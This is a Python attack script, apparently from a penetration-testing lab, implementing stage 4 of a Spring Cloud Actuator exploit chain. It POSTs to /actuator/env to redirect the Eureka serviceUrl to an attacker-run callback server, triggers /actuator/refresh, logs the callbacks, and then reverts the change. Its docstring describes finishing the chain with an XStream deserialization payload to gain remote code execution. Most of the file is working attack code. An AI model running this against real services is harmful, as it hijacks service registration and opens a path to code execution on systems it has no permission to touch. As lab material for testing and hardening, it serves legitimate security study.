#!/usr/bin/env python3
"""4단계 - 권한 상승·RCE 체인: /actuator/env POST + /actuator/refresh.

/actuator/env 에 POST 하면 실행 중인 애플리케이션의 설정 값을 바꿀 수 있다. Spring Cloud
애플리케이션이고 management.endpoint.env.post.enabled=true 인 경우에만 열려 있다(기본값은 false).
여기에 /actuator/refresh 를 호출하면 Eureka 클라이언트가 다시 만들어지면서 바뀐
eureka.client.serviceUrl.defaultZone 주소로 접속한다. 공격자는 이 콜백을 악의적인 레지스트리
응답(XStream 역직렬화 등)으로 바꿔 RCE 로 연결하는 체인을 시도한다.

이 랩에서 확인하는 것:
  - 게이트웨이: env POST 는 405(막혀 있다), refresh 는 200
  - 회원 서비스: env POST 200 → refresh 200 → 공격자 서버로 콜백(레지스트리 조회·등록·하트비트)
  - 부수 효과: refresh 만으로 게이트웨이가 Eureka 에 DOWN 으로 등록되어 health 503, readiness 실패가
    되었다(최종 실행). scripts/reset_gateway.sh 이 재시작으로 복구한다.

되돌리기는 실제 공격자가 하지 않는 랩 운영 조치다. 결과는 타이밍에 달렸다. 회원 서비스가 레지스트리를
떠난 뒤면 게이트웨이 경로가 사라져 404(검증 실행), 다시 등록된 뒤면 200(최종 실행).

역직렬화 RCE 의 완결 여부는 검증하지 않는다. 이 스크립트가 끝나면 랩을 계속 쓰기 위해
운영자가 회원 서비스 파드를 재시작해야 한다(scripts/reset_member.sh). 그 전에 서버 로그를
캡처해 두어야 파드의 로그가 사라지지 않는다.

사용: python3 07_rce_env_chain.py [콜백 대기 초=65]
"""
import http.server
import sys
import threading
import time

import labhttp as L

STAGE = "4-env-refresh-chain"
KEY = "eureka.client.serviceUrl.defaultZone"
ORIGINAL = "http://eureka-server:8761/eureka/"
MEMBER = "module-svc-member"
LISTEN_PORT = 8081

callbacks = []


class CallbackHandler(http.server.BaseHTTPRequestHandler):
    """공격자의 가짜 Eureka 서버. 요청 사실만 기록하고 404 로 답한다."""

    def _handle(self):
        callbacks.append({
            "ts": L.now_iso(), "command": self.requestline, "client": self.client_address[0],
            "headers": {name: value for name, value in self.headers.items()},
        })
        L.log(f"  <<< CALLBACK {self.client_address[0]}  {self.requestline}  "
              f"UA={self.headers.get('User-Agent')!r}  Accept={self.headers.get('Accept')!r}")
        self.send_response(404)
        self.send_header("Content-Length", "0")
        self.end_headers()

    do_GET = _handle
    do_POST = _handle
    do_PUT = _handle
    do_DELETE = _handle

    def log_message(self, *args):
        pass


def post_env(target, name, value, note):
    row, _ = L.request("POST", L.url(f"{target}/actuator/env"), body={"name": name, "value": value},
                       stage=STAGE, note=note)
    return row


def post_refresh(target, note):
    row, _ = L.request("POST", L.url(f"{target}/actuator/refresh"), stage=STAGE, note=note)
    return row


def main():
    hold = int(sys.argv[1]) if len(sys.argv) > 1 else 65
    L.log("=== 4단계 RCE 체인: env POST + refresh ===")
    evidence = {"key": KEY, "original": ORIGINAL}

    attacker_ip = L.pod_ip()
    attacker_zone = f"http://{attacker_ip}:{LISTEN_PORT}/xstream"
    evidence["attacker_zone"] = attacker_zone
    server = http.server.ThreadingHTTPServer(("0.0.0.0", LISTEN_PORT), CallbackHandler)
    threading.Thread(target=server.serve_forever, daemon=True).start()

    # 게이트웨이: env POST 는 기본적으로 막혀 있다(405). 허용된 회원 서비스와 대조하기 위해 남긴다.
    L.log("--- 게이트웨이: env POST(기본 비활성)와 refresh ---")
    evidence["gateway_env_status"] = post_env("", "lab.probe", "from-attacker", "gateway env POST (expect 405)")["status"]
    evidence["gateway_refresh_status"] = post_refresh("", "gateway refresh")["status"]

    # 회원 서비스: Eureka 주소를 공격자 URL 로 교체한다.
    L.log("--- 회원 서비스: eureka.client.serviceUrl.defaultZone 교체 ---")
    evidence["member_env_status"] = post_env(MEMBER, KEY, attacker_zone, "member env POST")["status"]
    evidence["member_refresh_status"] = post_refresh(MEMBER, "member refresh")["status"]

    L.log(f"콜백 대기 {hold}초 ...")
    time.sleep(hold)
    evidence["callbacks"] = list(callbacks)
    L.log(f"콜백 {len(callbacks)}건 수신")

    # 되돌리기는 랩 운영 조치다. 회원 서비스가 레지스트리에 아직 없으면 게이트웨이 경로가 404 이 된다.
    L.log("--- 되돌리기 시도(게이트웨이 경유, 랩 운영 조치) ---")
    evidence["restore_env_status"] = post_env(MEMBER, KEY, ORIGINAL, "restore attempt via gateway")["status"]
    evidence["restore_refresh_status"] = post_refresh(MEMBER, "restore attempt via gateway")["status"]
    server.shutdown()

    left = evidence["restore_env_status"] == 404
    evidence["member_left_registry"] = left
    L.log(f"회원 서비스가 레지스트리에서 이탈: {left}. "
          f"계속하려면 운영자가 파드를 재시작해야 한다(scripts/reset_member.sh).")

    L.save("env-refresh-chain.json", evidence)
    L.log("저장: env-refresh-chain.json")


if __name__ == "__main__":
    main()
